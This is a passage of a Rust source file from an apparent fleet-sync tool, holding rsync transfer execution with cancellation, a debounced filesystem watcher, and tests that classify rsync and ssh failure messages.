    ) -> Result<Vec<TransferOutcome>, SyncError> {
        let cancellation = SyncCancellation::new();
        execute_all_with_cancel(transfers, verify, concurrency, &cancellation).await
    }

    /// Runs every transfer with cooperative cancellation.
    ///
    /// # Errors
    ///
    /// Returns the first transfer's [`SyncError`], including cancellation,
    /// process-start, output-reader, and local-destination failures.
    pub async fn execute_all_with_cancel(
        transfers: &[Transfer],
        verify: &[String],
        concurrency: usize,
        cancellation: &SyncCancellation,
    ) -> Result<Vec<TransferOutcome>, SyncError> {
        if cancellation.is_cancelled() {
            return Err(SyncError::Cancelled {
                remote_state_unknown: false,
            });
        }
        if !can_run_concurrently(transfers) {
            let mut outcomes = Vec::with_capacity(transfers.len());
            let mut remaining = crate::contract::AGGREGATE_OUTPUT_CEILING_BYTES;
            let output_ceiling = aggregate_stream_ceiling(transfers.len(), !verify.is_empty());
            for transfer in transfers {
                let mut outcome =
                    execute_with_cancel_limited(transfer, verify, cancellation, output_ceiling)
                        .await?;
                cap_one_output(&mut outcome, &mut remaining);
                outcomes.push(outcome);
            }
            return Ok(outcomes);
        }
        // `buffered` starts at most `concurrency` processes and yields in
        // transfer order. Consuming it incrementally applies the aggregate
        // budget before the next result is retained, instead of collecting an
        // unbounded number of per-host outputs and trimming them afterwards.
        let output_ceiling = aggregate_stream_ceiling(transfers.len(), !verify.is_empty());
        let mut pending = Vec::with_capacity(transfers.len());
        for transfer in transfers {
            pending.push(execute_with_cancel_limited(
                transfer,
                verify,
                cancellation,
                output_ceiling,
            ));
        }
        let mut stream = futures::stream::iter(pending).buffered(concurrency.max(1));
        let mut outcomes = Vec::with_capacity(transfers.len());
        let mut remaining = crate::contract::AGGREGATE_OUTPUT_CEILING_BYTES;
        let mut first_error = None;
        while let Some(result) = stream.next().await {
            match result {
                Ok(mut outcome) => {
                    cap_one_output(&mut outcome, &mut remaining);
                    outcomes.push(outcome);
                }
                Err(error) => {
                    // `buffered` owns other active transfer futures. Request
                    // their explicit cleanup, then keep polling the stream so
                    // each child is killed, reaped, and drained before this
                    // batch returns the first failure.
                    if first_error.is_none() {
                        first_error = Some(error);
                        cancellation.cancel();
                    }
                }
            }
        }
        first_error.map_or(Ok(outcomes), Err)
    }

    /// Runs one transfer, and its verify hook if it has one.
    ///
    /// # Errors
    ///
    /// [`SyncError::NotRunnable`] when `rsync` is not on this machine — which is
    /// worth naming, because the alternative is a fleet-wide sync that reports
    /// every host as failed. [`SyncError::DestinationCreate`] when a local pull
    /// destination cannot be prepared before the process starts.
    pub async fn execute(
        transfer: &Transfer,
        verify: &[String],
    ) -> Result<TransferOutcome, SyncError> {
        let cancellation = SyncCancellation::new();
        execute_with_cancel(transfer, verify, &cancellation).await
    }

    /// Runs one transfer and its verify hook with cooperative cancellation.
    ///
    /// # Errors
    ///
    /// Returns [`SyncError::Cancelled`] when cancellation is requested, or a
    /// process, output-reader, or local-destination error from the transfer.
    pub async fn execute_with_cancel(
        transfer: &Transfer,
        verify: &[String],
        cancellation: &SyncCancellation,
    ) -> Result<TransferOutcome, SyncError> {
        execute_with_cancel_limited(transfer, verify, cancellation, OUTPUT_CEILING_BYTES).await
    }

    fn prepare_local_destination(
        transfer: &Transfer,
        dry_run: bool,
        local_push: bool,
    ) -> Result<Option<DestinationGuard>, SyncError> {
        // rsync creates the last component of a destination but not its
        // parents, so a pull into `~/fleet/logs/{host}` fails with a bare
        // "No such file or directory" the first time each host is seen — which
        // is every host, on the first run. `--mkpath` would fix it, but only on
        // rsync 3.2.3 and later; creating the directory here works everywhere
        // and needs no version test. A push's remote root is the operator's own
        // declared destination and is left alone.
        if let Some(local) = &transfer.local {
            validate_local_transfer(
                &local.profile,
                &local.sources,
                &transfer.destination,
                local.delete,
            )?;
        }
        let local_parent_guarded = transfer
            .local
            .as_ref()
            .is_some_and(|local| local.parent_guarded);
        if !dry_run
            && !transfer.destination_is_remote
            && !transfer.destination.is_empty()
            && (!local_push || transfer.mkpath)
            && !local_parent_guarded
        {
            // `std::fs` rather than `tokio::fs`: one `mkdir -p` before spawning a
            // process is not worth a filesystem feature on the tokio dependency.
            let destination_path = if local_push {
                super::local_destination_parent(&transfer.destination)
            } else {
                Path::new(&transfer.destination).to_path_buf()
            };
            return Ok(Some(DestinationGuard::prepare(&destination_path).map_err(
                |error| SyncError::DestinationCreate {
                    path: transfer.destination.clone(),
                    message: error.to_string(),
                },
            )?));
        }
        Ok(None)
    }

    async fn execute_with_cancel_limited(
        transfer: &Transfer,
        verify: &[String],
        cancellation: &SyncCancellation,
        output_ceiling: usize,
    ) -> Result<TransferOutcome, SyncError> {
        if cancellation.is_cancelled() {
            return Err(SyncError::Cancelled {
                remote_state_unknown: false,
            });
        }
        let dry_run = is_dry_run(&transfer.argv);
        let local_push = transfer
            .local
            .as_ref()
            .is_some_and(|local| local.direction == super::Direction::Push);
        let mut destination = prepare_local_destination(transfer, dry_run, local_push)?;
        let ProcessOutput {
            status,
            stdout,
            stderr,
            truncated,
        } = run_process(
            &transfer.argv,
            None,
            cancellation,
            true,
            "rsync",
            output_ceiling,
        )
        .await?;

        let mut outcome = TransferOutcome {
            host: transfer.host.clone(),
            exit: status.code().unwrap_or(-1),
            stdout: decode_output(stdout),
            stderr: decode_output(stderr),
            verify_exit: None,
            truncated,
        };

        // A verify hook on a failed transfer would check a tree that is
        // knowingly incomplete, and report a second failure for the same cause.
        if !dry_run
            && !verify.is_empty()
            && outcome.exit == 0
            && !transfer.destination_is_remote
            && !local_push
        {
            if cancellation.is_cancelled() {
                return Err(SyncError::Cancelled {
                    remote_state_unknown: false,
                });
            }
            match run_process(
                verify,
                Some(Path::new(&transfer.destination)),
                cancellation,
                false,
                "verify",
                output_ceiling,
            )
            .await
            {
                Ok(verified) => {
                    outcome.verify_exit = Some(verified.status.code().unwrap_or(-1));
                    outcome.truncated |= verified.truncated;
                }
                Err(SyncError::Cancelled {
                    remote_state_unknown,
                }) => {
                    return Err(SyncError::Cancelled {
                        remote_state_unknown,
                    });
                }
                Err(_) => outcome.verify_exit = Some(-1),
            }
        }
        if outcome.ok()
            && let Some(destination) = destination.as_mut()
        {
            destination.commit();
        }
        Ok(outcome)
    }
}

#[cfg(feature = "system")]
mod watch {
    use std::path::PathBuf;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Duration;

    use notify::{RecursiveMode, Watcher as _};

    use super::{SyncCancellation, SyncError};

    /// Whether an event describes a change worth syncing.
    ///
    /// This filter is not an optimisation, it is what stops the watcher driving
    /// itself in a circle. `rsync` *reads* every source file, inotify reports
    /// each read as an access event, and a watcher that treats those as changes
    /// re-syncs, which reads the files again. Measured before the filter went
    /// in: an idle watch on three files ran a transfer roughly twice a second,
    /// forever.
    fn is_real_change(event: &notify::Result<notify::Event>) -> bool {
        use notify::event::{EventKind, ModifyKind};

        let Ok(event) = event else {
            // An error from the watcher is worth a resync: the usual cause is a
            // dropped event queue, which means changes were missed.
            return true;
        };
        match event.kind {
            // Access-time updates are the same feedback loop wearing a
            // different hat. Permission and ownership changes still count,
            // because `rsync -a` propagates them.
            EventKind::Access(_)
            | EventKind::Modify(ModifyKind::Metadata(notify::event::MetadataKind::AccessTime)) => {
                false
            }
            _ => true,
        }
    }

    /// How long the watcher waits for quiet before syncing.
    ///
    /// A single editor save fires several filesystem events — write, chmod,
    /// rename of a temporary file — and a build fires thousands. Debouncing is
    /// what turns that into one transfer instead of one per event.
    pub const DEBOUNCE: Duration = Duration::from_millis(400);

    /// Marks the watch dirty when an event can affect the source tree.
    ///
    /// The event itself is intentionally not retained. A resync reads the
    /// current tree, and a watcher error is treated as dirty so a dropped
    /// backend queue cannot turn into a silent missed update.
    fn signal(tx: &tokio::sync::watch::Sender<()>, event: &notify::Result<notify::Event>) {
        if is_real_change(event) {
            let _ = tx.send(());
        }
    }

    /// The platform watcher over a sync's sources, kept armed.
    ///
    /// A backend watches an inode, not a name: inotify drops the watch when a
    /// source is deleted, and `notify` never adds it back. A source directory
    /// removed and recreated, or a source file replaced by an editor's
    /// rename-on-save, therefore fired once and then never again, while the
    /// watch went on looking healthy. Each source's parent is watched too, for
    /// events naming the source itself; one that creates, removes or renames a
    /// source, or a watcher error, re-establishes the source watches before the
    /// next sync. Re-arming unwatches first: `FSEvents` appends a path to its
    /// stream on every `watch` without checking for one already there.
    struct SourceWatch {
        watcher: notify::RecommendedWatcher,
        sources: Arc<[PathBuf]>,
        rearm: Arc<AtomicBool>,
    }

    impl SourceWatch {
        fn new(paths: &[PathBuf], tx: tokio::sync::watch::Sender<()>) -> Result<Self, SyncError> {
            // Absolute, so the parent's events and the source's own name the
            // source the same way.
            let sources: Arc<[PathBuf]> = paths
                .iter()
                .map(|path| std::path::absolute(path).unwrap_or_else(|_| path.clone()))
                .collect();
            // FSEvents reports canonical paths, so a source under a symbolic
            // link (`/tmp` on macOS) is matched by its resolved name as well.
            let mut names: Vec<PathBuf> = sources.to_vec();
            for source in sources.iter() {
                if let Ok(resolved) = std::fs::canonicalize(source)
                    && !names.contains(&resolved)
                {
                    names.push(resolved);
                }
            }
            let watched: Arc<[PathBuf]> = names.into();
            let rearm = Arc::new(AtomicBool::new(false));
            let flag = Arc::clone(&rearm);
            let mut backend = notify::recommended_watcher(move |event| {
                if !concerns_sources(&event, &watched) {
                    return;
                }
                if names_a_source(&event, &watched) {
                    flag.store(true, Ordering::Release);
                }
                // A send failure means the receiver is gone, i.e. the watch is
                // over.
                signal(&tx, &event);
            })
            .map_err(|e| SyncError::NotRunnable {
                message: e.to_string(),
            })?;
            for (path, source) in paths.iter().zip(sources.iter()) {
                backend
                    .watch(source, RecursiveMode::Recursive)
                    .map_err(|e| SyncError::NotRunnable {
                        message: format!("cannot watch {}: {e}", path.display()),
                    })?;
                // Best effort: without it the source is watched as before,
                // and only a replacement goes unseen.
                if let Some(parent) = source.parent() {
                    let _ = backend.watch(parent, RecursiveMode::NonRecursive);
                }
            }
            Ok(Self {
                watcher: backend,
                sources,
                rearm,
            })
        }

        /// Watches again any source whose watch the backend may have dropped.
        ///
        /// A source that is still missing stays unwatched; its parent reports
        /// the moment it returns, which asks for this again.
        fn rearm(&mut self) {
            if self.rearm.swap(false, Ordering::AcqRel) {
                for source in self.sources.iter() {
                    let _ = self.watcher.unwatch(source);
                    let _ = self.watcher.watch(source, RecursiveMode::Recursive);
                }
            }
        }
    }

    /// Whether an event can affect a source: a parent's other entries cannot.
    fn concerns_sources(event: &notify::Result<notify::Event>, sources: &[PathBuf]) -> bool {
        match event {
            Ok(event) if !event.paths.is_empty() => event
                .paths
                .iter()
                .any(|path| sources.iter().any(|source| path.starts_with(source))),
            _ => true,
        }
    }

    /// Whether an event may have replaced a source or lost its watch.
    ///
    /// Only a creation, removal or rename of the source itself, a rescan
    /// request or an error qualifies; an ordinary edit of a source file names
    /// the source too, and re-arming on every save would churn the backend.
    fn names_a_source(event: &notify::Result<notify::Event>, sources: &[PathBuf]) -> bool {
        use notify::event::{EventKind, ModifyKind};

        let Ok(event) = event else {
            return true;
        };
        if event.need_rescan() {
            return true;
        }
        matches!(
            event.kind,
            EventKind::Create(_) | EventKind::Remove(_) | EventKind::Modify(ModifyKind::Name(_))
        ) && event
            .paths
            .iter()
            .any(|path| sources.iter().any(|source| path == source))
    }

    /// Runs the dirty loop behind [`watch`].
    ///
    /// A watch channel keeps only its latest value, so an arbitrary number of
    /// filesystem events retains one unit value and schedules one follow-up
    /// pass. The receiver marks the value seen before the callback starts; an
    /// event racing the callback's completion therefore advances the version
    /// again and is observed by the next `changed` call.
    async fn run_until_stopped<F, Fut>(
        receiver: &mut tokio::sync::watch::Receiver<()>,
        on_change: &mut F,
        cancellation: &SyncCancellation,
        debounce: Duration,
    ) -> Result<(), SyncError>
    where
        F: FnMut() -> Fut,
        Fut: std::future::Future<Output = Result<(), SyncError>>,
    {
        if cancellation.is_cancelled() {
            return Ok(());
        }
        on_change().await?;
        loop {
            tokio::select! {
                () = cancellation.cancelled() => return Ok(()),
                changed = receiver.changed() => {
                    if changed.is_err() {
                        return Ok(());
                    }
                }
            }
            // Keep waiting for a quiet period. `changed` already marked the
            // first dirty version as seen, and `borrow_and_update` marks any
            // versions that arrived during this quiet period. A closed
            // sender still leaves the current dirty pass useful, so closure
            // means "no further debounce" rather than dropping this pass.
            loop {
                tokio::select! {
                    () = cancellation.cancelled() => return Ok(()),
                    () = tokio::time::sleep(debounce) => {}
                }
                let changed = receiver.has_changed().is_ok_and(|changed| changed);
                if !changed {
                    break;
                }
                receiver.borrow_and_update();
            }
            if cancellation.is_cancelled() {
                return Ok(());
            }
            on_change().await?;
        }
    }

    /// Watches `paths` and calls `on_change` after each quiet period.
    ///
    /// Runs until the future is dropped or a watch cannot be established. The
    /// first call happens immediately, so a watch starts from a synchronised
    /// state rather than from whatever the last edit happened to be.
    ///
    /// # Errors
    ///
    /// [`SyncError::NotRunnable`] when the platform watcher cannot be created
    /// or a path cannot be watched — a missing source directory is the usual
    /// cause, and silently watching nothing would look like a working sync that
    /// never fires.
    pub async fn watch<F, Fut>(paths: &[PathBuf], mut on_change: F) -> Result<(), SyncError>
    where
        F: FnMut() -> Fut,
        Fut: std::future::Future<Output = ()>,
    {
        let cancellation = SyncCancellation::new();
        let (tx, mut rx) = tokio::sync::watch::channel(());
        let mut sources = SourceWatch::new(paths, tx)?;
        if cancellation.is_cancelled() {
            return Ok(());
        }
        on_change().await;
        while !cancellation.is_cancelled() && rx.changed().await.is_ok() {
            loop {
                tokio::select! {
                    () = cancellation.cancelled() => return Ok(()),
                    () = tokio::time::sleep(DEBOUNCE) => {}
                }
                let changed = rx.has_changed().is_ok_and(|changed| changed);
                if !changed {
                    break;
                }
                rx.borrow_and_update();
            }
            if cancellation.is_cancelled() {
                return Ok(());
            }
            sources.rearm();
            on_change().await;
        }
        Ok(())
    }

    /// Watches `paths`, propagating cancellation through an active callback.
    ///
    /// The callback owns the same [`SyncCancellation`] value supplied by the
    /// caller (usually by cloning it into its closure). A callback error ends
    /// the watch and is returned to the caller; it is never converted into a
    /// successful idle watch.
    ///
    /// # Errors
    ///
    /// Returns [`SyncError::NotRunnable`] when the platform watcher cannot be
    /// created or a path cannot be watched, or the callback's own
    /// [`SyncError`] when it fails.
    pub async fn watch_with_cancel<F, Fut>(
        paths: &[PathBuf],
        cancellation: &SyncCancellation,
        mut on_change: F,
    ) -> Result<(), SyncError>
    where
        F: FnMut() -> Fut,
        Fut: std::future::Future<Output = Result<(), SyncError>>,
    {
        // The callback runs on notify's thread. A watch channel gives it a
        // nonblocking, one-value dirty signal instead of retaining one heap
        // event for every write in a build or editor save storm.
        let (tx, mut rx) = tokio::sync::watch::channel(());
        let mut sources = SourceWatch::new(paths, tx)?;
        let mut armed = || {
            sources.rearm();
            on_change()
        };
        run_until_stopped(&mut rx, &mut armed, cancellation, DEBOUNCE).await
    }

    #[cfg(test)]
    #[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
    mod tests {
        use std::sync::Arc;
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::time::Duration;

        use super::{names_a_source, run_until_stopped, signal};

        async fn wait_for(signal: tokio::sync::oneshot::Receiver<()>) {
            tokio::time::timeout(Duration::from_secs(1), signal)
                .await
                .unwrap()
                .unwrap();
        }

        #[test]
        fn only_a_replacement_or_a_lost_queue_rearms_the_source_watches() {
            // FSEvents appends a stream path on every `watch`, so a re-arm on
            // each edit of a watched file grew the stream without bound.
            use notify::event::{
                CreateKind, DataChange, EventKind, Flag, ModifyKind, RemoveKind, RenameMode,
            };

            let source = std::path::PathBuf::from("/w/src/file.txt");
            let sources = [source.clone()];
            let on = |kind: EventKind, path: &std::path::Path| {
                Ok(notify::Event::new(kind).add_path(path.to_path_buf()))
            };
            let edit = on(
                EventKind::Modify(ModifyKind::Data(DataChange::Content)),
                &source,
            );
            assert!(!names_a_source(&edit, &sources));
            let inner = on(
                EventKind::Create(CreateKind::File),
                std::path::Path::new("/w/src/other.txt"),
            );
            assert!(!names_a_source(&inner, &sources));
            for kind in [
                EventKind::Create(CreateKind::File),
                EventKind::Remove(RemoveKind::File),
                EventKind::Modify(ModifyKind::Name(RenameMode::To)),
            ] {
                assert!(names_a_source(&on(kind, &source), &sources), "{kind:?}");
            }
            let rescan = Ok(notify::Event::new(EventKind::Other).set_flag(Flag::Rescan));
            assert!(names_a_source(&rescan, &sources));
            assert!(names_a_source(
                &Err(notify::Error::generic("event queue overflow")),
                &sources
            ));
        }

        #[test]
        fn access_events_are_filtered_but_watcher_errors_mark_dirty() {
            let (tx, receiver) = tokio::sync::watch::channel(());
            let access = Ok(notify::Event::new(notify::event::EventKind::Access(
                notify::event::AccessKind::Any,
            )));
            signal(&tx, &access);
            assert!(!receiver.has_changed().unwrap());

            let error = Err(notify::Error::generic("event queue overflow"));
            signal(&tx, &error);
            assert!(receiver.has_changed().unwrap());
        }

        #[tokio::test]
        async fn an_idle_watch_stops_without_another_filesystem_event() {
            let (_sender, mut receiver) = tokio::sync::watch::channel(());
            let cancellation = super::SyncCancellation::new();
            let worker_cancellation = cancellation.clone();
            let (started, ready) = tokio::sync::oneshot::channel();
            let mut task = tokio::spawn(async move {
                let mut started = Some(started);
                let mut callback = || {
                    let started = started.take();
                    async move {
                        if let Some(started) = started {
                            let _ = started.send(());
                        }
                        Ok(())
                    }
                };
                run_until_stopped(
                    &mut receiver,
                    &mut callback,
                    &worker_cancellation,
                    Duration::ZERO,
                )
                .await
            });
            wait_for(ready).await;
            cancellation.cancel();
            let stopped = tokio::time::timeout(Duration::from_secs(1), &mut task).await;
            if stopped.is_err() {
                task.abort();
                let _ = task.await;
            }
            assert!(
                stopped.is_ok(),
                "idle cancellation waited for a filesystem event"
            );
            stopped.unwrap().unwrap().unwrap();
        }

        #[tokio::test]
        async fn a_flood_during_a_blocked_callback_keeps_one_follow_up_and_the_final_race() {
            let (tx, mut receiver) = tokio::sync::watch::channel(());
            let calls = Arc::new(AtomicUsize::new(0));
            let loop_calls = Arc::clone(&calls);
            let completion_signal = tx.clone();

            let (first_started_tx, first_started_rx) = tokio::sync::oneshot::channel();
            let (second_started_tx, second_started_rx) = tokio::sync::oneshot::channel();
            let (third_started_tx, third_started_rx) = tokio::sync::oneshot::channel();
            let (release_first_tx, release_first_rx) = tokio::sync::oneshot::channel();
            let (release_second_tx, release_second_rx) = tokio::sync::oneshot::channel();

            let task = tokio::spawn(async move {
                let mut first_started = Some(first_started_tx);
                let mut second_started = Some(second_started_tx);
                let mut third_started = Some(third_started_tx);
                let mut release_first = Some(release_first_rx);
                let mut release_second = Some(release_second_rx);
                let mut completion_signal = Some(completion_signal);
                let mut callback = || {
                    let call = loop_calls.fetch_add(1, Ordering::SeqCst) + 1;
                    let started = match call {
                        1 => first_started.take(),
                        2 => second_started.take(),
                        3 => third_started.take(),
                        _ => None,
                    };
                    let release = match call {
                        1 => release_first.take(),
                        2 => release_second.take(),
                        _ => None,
                    };
                    let completion_signal = if call == 2 {
                        completion_signal.take()
                    } else {
                        None
                    };
                    async move {
                        if let Some(started) = started {
                            let _ = started.send(());
                        }
                        if let Some(release) = release {
                            let _ = release.await;
                        }
                        if let Some(signal) = completion_signal {
                            let _ = signal.send(());
                        }
                        Ok(())
                    }
                };

                let cancellation = super::SyncCancellation::new();
                run_until_stopped(&mut receiver, &mut callback, &cancellation, Duration::ZERO)
                    .await
                    .unwrap();
            });

            wait_for(first_started_rx).await;
            // A blocked callback must retain one dirty indication regardless
            // of how many events the backend reports while it is busy.
            for _ in 0..16_384 {
                tx.send(()).unwrap();
            }
            release_first_tx.send(()).unwrap();

            wait_for(second_started_rx).await;
            // This signal is emitted after the second callback's awaited work
            // and immediately before it returns. It must remain visible as a
            // third pass rather than being cleared with the second one.
            release_second_tx.send(()).unwrap();

            wait_for(third_started_rx).await;
            drop(tx);
            tokio::time::timeout(Duration::from_secs(1), task)
                .await
                .unwrap()
                .unwrap();
            assert_eq!(calls.load(Ordering::SeqCst), 3);
        }
    }
}

#[cfg(all(test, feature = "system"))]
#[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
mod watch_tests {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::time::Duration;

    #[tokio::test]
    async fn reading_the_sources_does_not_retrigger_the_watch() {
        // The regression this exists for: rsync reads every source file,
        // inotify reports each read, and a watcher that treats reads as changes
        // syncs forever. Measured before the filter: an idle watch on three
        // files ran a transfer about twice a second.
        let dir = spacedeck_test_support::scratch_root().join(format!(
            "spacedeck-watch-{}-{}",
            std::process::id(),
            "loop"
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for name in ["a.txt", "b.txt", "c.txt"] {
            std::fs::write(dir.join(name), "x").unwrap();
        }

        let calls = Arc::new(AtomicUsize::new(0));
        let counter = Arc::clone(&calls);
        let watched = dir.clone();
        let task = tokio::spawn(async move {
            let _ = super::watch(std::slice::from_ref(&watched), || {
                let counter = Arc::clone(&counter);
                let watched = watched.clone();
                async move {
                    counter.fetch_add(1, Ordering::SeqCst);
                    // Stand in for rsync: open and read every source.
                    if let Ok(entries) = std::fs::read_dir(&watched) {
                        for entry in entries.flatten() {
                            let _ = std::fs::read(entry.path());
                        }
                    }
                }
            })
            .await;
        });

        // A sync arriving is polled for, so a loaded host only slows the
        // test; staying quiet can only be watched for, over five debounce
        // periods, in which the old loop synced about twice a second.
        let reached = |want: usize| {
            let calls = Arc::clone(&calls);
            async move {
                let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
                while calls.load(Ordering::SeqCst) < want {
                    assert!(
                        tokio::time::Instant::now() < deadline,
                        "sync {want} did not run within 30 s"
                    );
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
            }
        };
        let quiet = 5 * super::DEBOUNCE;

        reached(1).await;
        tokio::time::sleep(quiet).await;
        let idle = calls.load(Ordering::SeqCst);
        assert_eq!(idle, 1, "the watcher retriggered itself {idle} times");

        std::fs::write(dir.join("d.txt"), "new").unwrap();
        reached(2).await;
        tokio::time::sleep(quiet).await;
        assert_eq!(
            calls.load(Ordering::SeqCst),
            2,
            "a real change did not fire exactly one sync"
        );

        task.abort();
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(feature = "system")]
pub use run::{
    TransferOutcome, can_run_concurrently, every_source_absent, execute, execute_all,
    execute_all_with_cancel, execute_with_cancel,
};
#[cfg(feature = "system")]
pub use watch::{DEBOUNCE, watch, watch_with_cancel};

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
mod tests {
    use super::*;

    #[cfg(feature = "system")]
    fn outcome(exit: i32, stderr: &str) -> TransferOutcome {
        TransferOutcome {
            host: "relay01".to_owned(),
            exit,
            stdout: String::new(),
            stderr: stderr.to_owned(),
            verify_exit: None,
            truncated: false,
        }
    }

    // Captured verbatim from `spacedeck sync push-dotfiles --plan` against a
    // fleet with three machines switched off.
    #[cfg(feature = "system")]
    const UNREACHABLE_STDERR: &str = "\
ssh: connect to host relay01 port 22: No route to host\n\
rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n";

    #[cfg(feature = "system")]
    #[test]
    fn a_host_that_is_off_is_told_apart_from_a_transfer_that_failed() {
        let off = outcome(255, UNREACHABLE_STDERR);
        assert!(off.unreachable());
        assert_eq!(
            off.unreachable_reason(),
            "connect to host relay01 port 22: No route to host"
        );
    }

    // What the system `ssh` says when the alias is absent from the file *it*
    // reads. Captured from a container reached by every other verb through an
    // ssh_config that OpenSSH did not read, because OpenSSH roots the path at
    // the passwd home and spacedeck roots it at `$HOME`.
    #[cfg(feature = "system")]
    const UNRESOLVED_STDERR: &str = "\
ssh: Could not resolve hostname bare-box: Name or service not known\n\
rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n";

    #[cfg(feature = "system")]
    #[test]
    fn a_name_ssh_could_not_resolve_is_told_apart_from_a_machine_that_is_off() {
        let unresolved = outcome(255, UNRESOLVED_STDERR);
        assert!(unresolved.unreachable());
        assert_eq!(unresolved.alias_unresolved(), Some("bare-box"));

        // The ordinary switched-off host must not be mistaken for one, or every
        // fleet-wide sync against a sleeping machine grows a paragraph about
        // configuration files.
        assert_eq!(outcome(255, UNREACHABLE_STDERR).alias_unresolved(), None);
    }

    #[cfg(feature = "system")]
    #[test]
    fn the_hint_is_given_only_when_the_two_host_tables_actually_disagree() {
        let ssh =
            crate::ssh::SshConfigFile::parse("Host bare-box\n  HostName 127.0.0.1\n  Port 2222\n");
        let path = std::path::Path::new("/scratch/.ssh/config");

        let hint = alias_resolution_hint("bare-box", &ssh, path)
            .expect("spacedeck resolves this alias and rsync's ssh did not");
        assert!(hint.contains("/scratch/.ssh/config"), "{hint}");
        assert!(hint.contains("bare-box is 127.0.0.1"), "{hint}");

        // A name neither side knows is a typo. rsync has already said so, and a
        // second sentence blaming the configuration would be wrong.
        assert_eq!(alias_resolution_hint("typo", &ssh, path), None);
    }

    #[cfg(feature = "system")]
    #[test]
    fn exit_255_alone_is_not_an_unreachable_host() {
        // 255 is rsync's catch-all, so the ssh diagnostic has to be there too
        // — otherwise a real protocol failure would be quietly reported as a
        // switched-off machine and never investigated.
        let other = outcome(
            255,
            "rsync error: protocol incompatibility (code 2) at compat.c(622)\n",
        );
        assert!(!other.unreachable());
    }

    #[cfg(feature = "system")]
    #[test]
    fn an_unrecognised_failure_is_shown_whole_rather_than_paraphrased() {
        let odd = outcome(255, "something nobody has seen before\n");
        assert_eq!(odd.unreachable_reason(), "something nobody has seen before");
    }

    #[cfg(feature = "system")]
    #[test]
    fn a_source_that_is_not_there_is_not_the_same_as_a_transfer_that_went_wrong() {
        // What rsync 3.2.7 actually says for a pull whose source root is
        // missing, which is the ordinary state of a host that has not run the
        // workload yet.
        let absent = outcome(
            23,
            "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
             No such file or directory (2)\nrsync error: some files/attrs were not \
             transferred (see previous errors) (code 23)\n",
        );
        assert!(absent.source_absent());
        assert!(!absent.ok());
    }

    #[cfg(feature = "system")]
    #[test]
    fn a_missing_source_fails_a_fan_out_only_on_every_host() {
        let absent = || {
            outcome(
                23,
                "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\nrsync error: some files/attrs were not \
                 transferred (see previous errors) (code 23)\n",
            )
        };
        let mixed = [
            outcome(0, ""),
            absent(),
            outcome(12, "rsync: protocol error\n"),
        ];
        let every = super::every_source_absent(&mixed);
        assert!(!every);
        let failing: Vec<bool> = mixed.iter().map(|o| o.fails_fan_out(every)).collect();
        assert_eq!(failing, [false, false, true]);

        let all = [absent(), absent()];
        assert!(super::every_source_absent(&all));
        assert!(all.iter().all(|o| o.fails_fan_out(true)));
        assert!(!super::every_source_absent(&[]));
    }

    #[cfg(feature = "system")]
    #[test]
    fn exit_23_on_its_own_is_still_a_failure() {
        // 23 also covers a transfer that genuinely lost files. Treating the
        // code alone as "nothing there" would silence real partial failures,
        // which is the opposite of the point.
        let lost = outcome(
            23,
            "rsync: [receiver] mkstemp failed: Permission denied (13)\n\
             rsync error: some files/attrs were not transferred (code 23)\n",
        );
        assert!(!lost.source_absent());
    }

    // rsync 3.2.7's exit-23 summary, which accompanies every missing-source
    // report and every other partial failure alike.
    #[cfg(feature = "system")]
    const EXIT_23_SUMMARY: &str = "rsync error: some files/attrs were not transferred \
        (see previous errors) (code 23) at main.c(1338) [generator=3.2.7]\n";

    #[cfg(feature = "system")]
    #[test]
    fn a_missing_source_beside_a_real_failure_is_still_a_failure() {
        // The root's sibling is absent, and a file that *is* there could not
        // be read. Calling this "not there yet" would drop a permission fault
        // from the CLI's failure count.
        let denied = outcome(
            23,
            &format!(
                "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\n\
                 rsync: [sender] send_files failed to open \"/home/user/projects/project/out/run.json\": \
                 Permission denied (13)\n{EXIT_23_SUMMARY}"
            ),
        );
        assert!(!denied.source_absent());

        let receiver = outcome(
            23,
            &format!(
                "rsync: [sender] change_dir \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\n\
                 rsync: [receiver] write failed on \"/data/out\": No space left on device (28)\n\
                 {EXIT_23_SUMMARY}"
            ),
        );
        assert!(!receiver.source_absent());

        // The missing-source line survived the retention cap; whatever came
        // after it did not, so it cannot be vouched for.
        let mut clipped = outcome(
            23,
            "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
             No such file or directory (2)\n",
        );
        clipped.truncated = true;
        assert!(!clipped.source_absent());
    }

    #[cfg(feature = "system")]
    #[test]
    fn a_missing_source_is_recognised_from_either_rsync_message() {
        for line in [
            "rsync: [sender] link_stat \"/srv/logs\" failed: No such file or directory (2)",
            "rsync: [sender] change_dir \"/srv/logs\" failed: No such file or directory (2)",
            // rsync before 3.2 did not tag the role.
            "rsync: link_stat \"/srv/logs\" failed: No such file or directory (2)",
        ] {
            // Remote-shell noise around the diagnostics is not rsync's verdict.
            let stderr = format!(
                "Warning: Permanently added 'relay01' (ED25519) to the list of known hosts.\n\
                 {line}\n{EXIT_23_SUMMARY}"
            );
            assert!(outcome(23, &stderr).source_absent(), "{stderr}");
            assert!(only_missing_source_diagnostics(&stderr), "{stderr}");
            // Exit 23 is still required.
            assert!(!outcome(24, &stderr).source_absent(), "{stderr}");
        }
    }

    #[test]
    fn the_missing_source_classifier_accepts_nothing_it_cannot_name() {
        let missing =
            "rsync: [sender] link_stat \"/srv/logs\" failed: No such file or directory (2)\n";
